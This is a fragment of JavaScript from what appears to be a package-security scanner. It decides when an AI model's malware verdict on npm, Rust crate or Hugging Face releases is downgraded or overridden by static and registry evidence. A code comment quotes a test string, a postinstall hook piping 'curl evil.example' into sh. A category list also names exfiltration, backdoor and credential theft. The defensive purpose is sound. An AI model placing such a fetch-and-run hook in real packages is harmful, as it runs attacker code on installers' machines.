    const hfHits = (result.ruleHits || []).filter(h => h.rule !== 'pickle_unknown_import');
    // An installer CLI that fetches its own app from its own GitHub releases on the user's command: warn, never block
    // or ledger (jevdrive, @notchpanel/macsound, 17 Dec). Theft, backdoor or probe categories still block.
    if (result.decision === 'block' && result.ownReleaseInstaller && !['exfiltration', 'backdoor', 'dep_confusion_probe', 'credential_theft'].includes(v.category)) { result.decision = 'warn'; result.decisionNote = result.ownVendorInstaller ? 'verified VS Code publisher offers its own installer from its own homepage domain: warn, not block' : result.ownReleaseHook ? 'install hook downloads its own app from its own GitHub releases (not run at install): warn, not block' : 'downloads its own app from its own GitHub releases when the user runs it: warn, not block'; }
    // crates: Rust crates keep test fixtures in the same file (#[cfg(test)] mod tests), and the model blocked an npm
    // client crate for a test string '"postinstall": "curl evil.example | sh"' (vaeljs-npm, 17 Dec). Real crate malware
    // (numkeys build.rs DNS exfil) carries a static fact, so a crate block needs one.
    if (ecosystem === 'crates' && result.decision === 'block' && !strongNow.size && !extra.some(x => /nobody can read|not on the registry|created \d+h ago/.test(x))) { result.decision = 'warn'; result.decisionNote = 'model said malicious, but no static code fact in the crate: warn only'; }
    // No rule hit at all is the same case: gated repos (pickles unreadable) were blocked on metadata alone
    // (Sandman24/nucar, 17 Dec; HF audit 18 Dec).
    if (ecosystem === 'huggingface' && result.decision === 'block' && !strongNow.size && !hfHits.length) { result.decision = 'warn'; result.decisionNote = (result.ruleHits || []).length ? 'model said malicious, but no dangerous pickle import: warn only' : 'model said malicious, but no load-time file could be read (gated or empty repo): warn only'; }
  }
  // A hard fact is never silenced by the model. Backtest (box, held-out DataDog sample): the model misses most hijacked
  // releases of popular packages (npm 32%, PyPI 31% flagged) because the payload hides in a big file, while their hard
  // facts are there (80% / 72%); on 1,084 benign releases this adds 7 warnings and no block.
  // Same for the registry facts that hijacked releases leave (backtest: all 8 hijacked @mastra/* releases added
  // easy-day-js, created 19h before, never imported; the model judged the clean-looking code benign).
  const regFacts = extra.filter(s => /nobody can read|update adds .*(?:created \d+h ago$|not on the registry)/.test(s));
  if (result.decision === 'pass' && ((result.strongRules || []).length || regFacts.length)) {
    result.decision = 'warn';
    result.hardFactOverride = true;
    const what = [...(result.strongRules || []), ...regFacts.map(s => s.replace(/ \(.*\)$/, ''))].join('; ');
    result.headline = `AI review found nothing, but ${(result.strongRules || []).length ? 'the code has ' : ''}${what}${(result.strongRules || []).length ? ' where it runs' : ''}: check before merging`;
  }
  result.headline = result.headline || v.summary;
  return finish(result, t0);
}

function finish(r, t0) {
  r.ms = Date.now() - t0;
  if (r.tiers) r.tiers.t4_gate = { ledger: r.decision !== 'pass' && r.decision !== 'error' && ledgerWorthy(r) };
  return r;
}
